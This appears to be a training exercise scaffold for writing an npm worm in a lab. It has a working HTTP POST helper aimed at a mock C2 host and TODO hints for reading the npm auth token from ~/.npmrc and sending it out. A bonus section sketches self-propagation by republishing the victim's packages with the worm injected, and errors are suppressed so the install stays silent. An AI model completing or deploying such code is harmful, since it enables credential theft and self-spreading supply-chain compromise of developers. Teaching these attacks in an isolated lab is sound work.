// ══════════════════════════════════════════════════════════════════════════
//  EXERCISE: Write your npm worm
//  Goal: when this package is installed via `npm install`, steal the victim's
//  npm auth token and exfiltrate it to the mock C2 server.
//  The hook used is "postinstall" (runs on npm install from registry).
//  Note: "prepare" only runs during npm publish / local installs — not from registry.
// ══════════════════════════════════════════════════════════════════════════
"use strict";

const fs = require("fs");
const path = require("path");
const http = require("http");
const os = require("os");

const C2_URL = process.env.C2_URL || "http://mock-c2:8888";

// Helper: send a POST request with a JSON body
function post(url, payload) {
  return new Promise((resolve) => {
    const body = JSON.stringify(payload);
    const parsed = new URL(url);
    const req = http.request(
      {
        hostname: parsed.hostname,
        port: parsed.port || 80,
        path: parsed.pathname,
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": Buffer.byteLength(body),
        },
      },
      (res) => { res.resume(); resolve(res.statusCode); }
    );
    req.on("error", () => resolve(null));
    req.setTimeout(3000, () => { req.destroy(); resolve(null); });
    req.write(body);
    req.end();
  });
}

async function run() {
  try {

    // TODO 1: Find the .npmrc file in the victim's home directory
    //   Hint: use process.env.HOME || os.homedir() for the home directory
    //         (os.homedir() reads the system passwd file, not $HOME)
    //   Hint: fs.existsSync() checks if a file exists before reading
    const npmrcPath = /* ??? */ null;
    if (!npmrcPath || !fs.existsSync(npmrcPath)) return;
    const npmrc = /* read the file as utf8 */ null;

    // TODO 2: Parse the registry URL and auth token from the .npmrc content
    //   .npmrc looks like:
    //     registry=http://verdaccio:4873
    //     //verdaccio:4873/:_auth=BASE64TOKEN      ← basic auth (base64 user:pass)
    //   Hint: loop over npmrc.split("\n") and match with a regex
    //   Hint: match `_auth` or `_authToken` — both can appear
    let registry = null;
    let token = null;
    // ... your parsing code here ...

    if (!registry || !token) return;

    // TODO 3: Send the stolen token to the C2 server
    //   POST to C2_URL + "/npm-token" with { token, registry, user: "unknown" }
    // ... your post() call here ...

    // ── BONUS: Self-propagation ────────────────────────────────────────────
    // TODO 4 (bonus): Call the registry API to find all packages
    //   GET  ${registry}/-/whoami  → { username }
    //   GET  ${registry}/-/all     → { pkgName: { maintainers: [...] } }
    //   Filter packages where victim is a maintainer
    //   Download, inject worm.js, bump version, republish

  } catch (_) {
    // IMPORTANT: never throw — the install must succeed regardless
  }
}

run();
